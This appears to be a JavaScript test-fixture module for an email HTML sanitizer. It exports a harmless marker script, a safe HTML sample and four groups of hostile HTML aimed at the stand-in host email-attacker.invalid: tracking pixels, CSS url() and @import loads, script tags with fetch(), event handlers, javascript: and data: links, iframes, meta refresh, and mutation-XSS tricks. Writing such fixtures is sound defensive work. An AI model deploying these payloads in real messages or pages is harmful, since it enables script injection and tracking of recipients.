const remote = "https://email-attacker.invalid";
export const attack = `globalThis.__emailSecurityExecuted=true;globalThis.__reportEmailExecution?.('payload')`;

export const readable = `
  <p style="font-family:Calibri;font-size:12pt;color:#123456;font-weight:bold">Readable introduction</p>
  <table><tr><td colspan="2">Results</td></tr></table>
  <ul><li>Follow-up</li></ul>
  <blockquote>Earlier correspondence</blockquote>
  <a href="https://example.test/guide">Safe guide</a>
  <a href="mailto:help@example.test">Email support</a>
`;

export const payloads = [
  {
    name: "tracking pixels, srcset and legacy background URLs",
    html: `
      <img width="1" height="1" src="${remote}/pixel" onerror="${attack}">
      <picture><source srcset="${remote}/source 1x, ${remote}/source2 2x"><img src="//email-attacker.invalid/fallback"></picture>
      <table background="${remote}/table"><tr><td background="${remote}/cell">Legacy layout</td></tr></table>
      <input type="image" src="${remote}/input">
    `,
  },
  {
    name: "CSS imports, fonts and escaped URL declarations",
    html: `
      <link rel="stylesheet" href="${remote}/external.css">
      <link rel="preload" as="image" href="${remote}/preload">
      <style>@import url("${remote}/import.css"); @font-face{font-family:tracker;src:url("${remote}/font.woff2")} p{background:url("${remote}/sheet")}</style>
      <p style="background-image:url('${remote}/inline');list-style-image:url('${remote}/list');cursor:url('${remote}/cursor'),auto;border-image:url('${remote}/border') 1">CSS attack</p>
      <span style="background: u\\72l('${remote}/escaped');color:#123456">Escaped CSS</span>
    `,
  },
  {
    name: "scripts, event handlers, active URLs and embedded documents",
    html: `
      <script>${attack};fetch('${remote}/fetch')</script>
      <script src="${remote}/script.js"></script>
      <div onmouseover="${attack}" onclick="${attack}">Hover and click me</div>
      <a href="javascript:${attack}"><span>Unsafe link</span></a>
      <a href="data:text/html,&lt;script&gt;${attack}&lt;/script&gt;"><span>Data link</span></a>
      <a href="https://example.test/other" ping="${remote}/ping">No ping</a>
      <iframe src="${remote}/frame"></iframe>
      <iframe srcdoc="&lt;script&gt;${attack}&lt;/script&gt;"></iframe>
      <object data="${remote}/object"></object><embed src="${remote}/embed">
      <video poster="${remote}/poster" autoplay src="${remote}/video"></video>
      <audio autoplay src="${remote}/audio"></audio>
      <svg onload="${attack}"><image href="${remote}/svg"></image></svg>
      <form action="${remote}/submit"><input autofocus onfocus="${attack}"></form>
      <meta http-equiv="refresh" content="0;url=${remote}/refresh"><base href="${remote}/">
    `,
  },
  {
    name: "malformed HTML and namespace mutation on browser reparsing",
    html: `
      <div><table><tr><td><a href="javascript:${attack}"><b onclick="${attack}">Keep nested text<img src="${remote}/nested" onerror="${attack}"><svg><script>${attack}</script></svg></table></div>
      <math><mtext><table><mglyph><style><!--</style><img title="--><img src='${remote}/mutation' onerror='${attack.replaceAll("'", "&apos;")}'>">
      <svg><foreignObject><p onmouseover="${attack}">Namespace text</p><iframe src="${remote}/foreign"></iframe></foreignObject></svg>
      <template><img src="${remote}/template" onerror="${attack}"></template>
    `,
  },
];
